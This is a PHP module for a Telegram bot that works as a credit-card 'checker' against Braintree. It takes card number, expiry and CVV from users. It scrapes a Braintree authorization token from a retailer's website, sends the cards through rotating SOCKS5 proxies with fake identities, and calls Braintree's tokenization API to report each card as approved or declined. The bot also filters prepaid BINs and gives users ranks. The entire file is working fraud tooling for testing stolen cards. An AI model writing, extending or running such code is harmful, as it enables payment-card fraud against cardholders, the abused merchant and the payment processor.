<?php

list($cmd) = explode(" ", $message);
if($cmd == "/br" or $cmd == ".br" or $cmd == "!br"){
$NameGater ='Braintree';
$gateway = '/br :'.$NameGater;

is_gateroff($NameGater);
is_premium();
deleteprm($userId);
Contador($gateway);

IS_BANNED($userId,$chatId,$message_id);
sendaction($chatId, typing);

deleteprm($userId);

$lista = substr($message, 4);

if(empty($lista)){
$lista = $r_msg;
}if(empty($lista)){
$lista = $q_msg;}

if(empty($lista)){
bot('sendMessage', [
                'chat_id' =>$chatId,
                'disable_web_page_preview' => true,
    'reply_to_message_id'=>$message_id,
    'parse_mode'=>'HTML',
                'text' =>"<b>[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Security System
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Pasarela: <code>Braintree - Auth</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Status: <code>ONLINE! 🟩</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Format: <code>!br card|month|year|cvv</code>
━━━━━━━━━━━━━━━━</b>"
                ]);
        die();
}

$tiempo_inicial = microtime(true);

$card = json_encode(Parser1($lista));
$card = json_decode($card, true);
$cc = $card["card"];
$mes = $card["MES"];
$ano = $card["ANO"];
$cvv = $card["CVV"];
$valid = $card["valid"];

if($valid == "ERROR"){
reply_to($chatId,$message_id,$keyboard,"<b>Invalid format</b>");
die();
}

if(bannedbin(substr($cc, 0,6)) == true){
reply_to($chatId,$message_id,$keyboard,"<b>Bin Banned</b>.");
exit();
}

if ($gId == $Mi_Id) $Rank = "Owner";
elseif (verifiAdmin($userId)) $Rank = "Admin";
elseif (veritimepremium($userId)) $Rank = infouser($userId)['apodo'];
elseif (verifiCharAdmin($chatId)) $Rank = "Free User";
elseif (verifiUser($userId)) $Rank = "Free user";

is_Antispma($userId, $chatId, $messageId, $keyboard);
    
$res = bininfo(substr($cc, 0,6));
$type = $res['type'] ?? 'Unknown';
$bank = $res['bank'] ?? 'Unknown';
$brand = $res['brand'] ?? 'Unknown';
$scheme = $res['level'] ?? 'Unknown';
$country = $res['country'] ?? 'Unknown';
$emoji = $res['Emoji'] ?? '🏳️';

if($scheme == 'PREPAID'){
reply_to($chatId,$message_id,$keyboard,"<b>Bin PREPAID Banned</b>.");
die();
}

$messageidtoedit1 = bot('sendMessage', [
    'chat_id' =>$chatId,
    'disable_web_page_preview' => true,
'reply_to_message_id'=>$message_id,
'parse_mode'=>'HTML',
    'text' =>"<b>[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Braintree - Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Status: <code>CHECKING... 🟨</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gateway: <code>$NameGater</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$username</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>"
]);

$messageidtoedit = capture(json_encode($messageidtoedit1), '"message_id":', ',');

antisppre($userId);
antispFree($userId);

$rotate = rotate();
$socks5 = socks5();

if(strlen($ano) == 2){
    $ano = "20".$ano;
}

if(strlen($mes) == 1){
    $mes = "0".$mes;
}

$json = @file_get_contents("https://randomuser.me/api/?nat=us");
$data = json_decode($json, true);
$user = $data["results"][0] ?? null;

if (!$user) {
    $firstname = "John";
    $lastname = "Smith";
    $email = "john.smith" . rand(100,999) . "@gmail.com";
    $street = "123 Main St";
    $city = "New York";
    $state = "NY";
    $zip = "10001";
    $phone = "212" . rand(1111111,9999999);
} else {
    $providers = array('gmail.com', 'hotmail.com', 'yahoo.com', 'outlook.com');
    $provider = $providers[array_rand($providers)];
    $email = strtolower($user["name"]["first"]) . '.' . strtolower($user["name"]["last"]) . rand(10,99) . '@' . $provider;
    $firstname = $user["name"]["first"];
    $lastname = $user["name"]["last"];
    $street = ($user["location"]["street"]["name"] ?? "Main St") . ' ' . ($user["location"]["street"]["number"] ?? rand(100,999));
    $state = $user["location"]["state"] ?? "NY";
    $city = $user["location"]["city"] ?? "New York";
    $phone = $user["phone"] ?? "212" . rand(1111111,9999999);
    $zip = $user["location"]["postcode"] ?? "10001";
}

$curl = new CurlX;

$maxRetries = 3;
$retries = 0;
$response = "";
$status = "";

while ($retries < $maxRetries) {
    try {
        $cookie = uniqid();
        $server = ["METHOD" => "CUSTOM", "SERVER" => $socks5, "AUTH" => $rotate];

        $headers = [
            'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36',
        ];
        
        $req1 = $curl::Get('https://www.tasteofhome.com/collection/taste-of-home-christmas/', $headers, $cookie, $server);
        
        if (!$req1 || !$req1->success) {
            throw new Exception("Connection error #1");
        }

        $auth = trim(strip_tags($curl::ParseString($req1->body, '"braintree_authorization":"', '"')));
        
        if (empty($auth)) {
            throw new Exception("Could not get authorization token");
        }

        $headers = [
            'Accept: */*',
            'Authorization: Bearer ' . $auth,
            'Braintree-Version: 2018-05-10',
            'Content-Type: application/json',
            'Origin: https://assets.braintreegateway.com',
            'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36',
        ];

        $graphql_query = '{"clientSdkMetadata":{"source":"client","integration":"custom","sessionId":"' . uniqid() . '"},"query":"mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 cardholderName expirationMonth expirationYear binData { prepaid healthcare debit durbinRegulated commercial payroll issuingBank countryOfIssuance productId } } } }","variables":{"input":{"creditCard":{"number":"' . $cc . '","expirationMonth":"' . $mes . '","expirationYear":"' . $ano . '","cvv":"' . $cvv . '"},"options":{"validate":false}}},"operationName":"TokenizeCreditCard"}';

        $req2 = $curl::Post('https://payments.braintree-api.com/graphql', $graphql_query, $headers, $cookie, $server);

        if (!$req2 || !$req2->success) {
            throw new Exception("Connection error #2");
        }

        $tokenData = json_decode($req2->body, true);
        
        if (isset($tokenData['errors']) && !empty($tokenData['errors'])) {
            $errorMsg = $tokenData['errors'][0]['message'] ?? 'Card declined';
            $response = $errorMsg;
            $status = "Declined";
            break;
        }

        $token = $tokenData['data']['tokenizeCreditCard']['token'] ?? null;
        
        if (empty($token)) {
            throw new Exception("Token not received");
        }

        $response = "Card Approved - Token Generated";
        $status = "Approved";
        break;

    } catch (Exception $e) {
        $retries++;
        if ($retries >= $maxRetries) {
            $response = "Gateway Error - " . $e->getMessage();
            $status = "Error";
        }
        usleep(500000);
    }
}

$tiempo_final = microtime(true);
$tiempo = $tiempo_final - $tiempo_inicial;
$tiempo = number_format($tiempo, 2);

if (strpos(strtolower($response), 'approved') !== false || strpos(strtolower($response), 'token') !== false) {
    $statusIcon = "APPROVED 🟩";
} elseif (strpos(strtolower($status), 'declined') !== false) {
    $statusIcon = "DECLINED 🟥";
} else {
    $statusIcon = "$status";
}

bot('editMessageText',[
    'chat_id'=>$chatId,
    'disable_web_page_preview' => true,
    'message_id'=>$messageidtoedit,
    'text'=>"<b>[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Gate Auth: >_ $-Braintree - Auth
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Card: <code>$cc|$mes|$ano|$cvv</code> 
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Status: <code>$statusIcon</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Response: <code>$response</code>
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Country: <code>$country - $emoji</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Type: <code>$type - $brand - $scheme</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Bank: <code>$bank</code> 
━━━━━━━━━━━━━━━━
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Time: <code>{$tiempo}s</code> | Gate: <code>$NameGater</code>
[<a href='https://t.me/JRUMACHK_BOT/35'>ϟ</a>] Checked by: <a href='tg://user?id=$userId'>$username</a>[<code>$Rank</code>]
━━━━━━━━━━━━━━━━</b>",
'parse_mode'=>'html',
'reply_to_message_id'=> $message_id]);

}
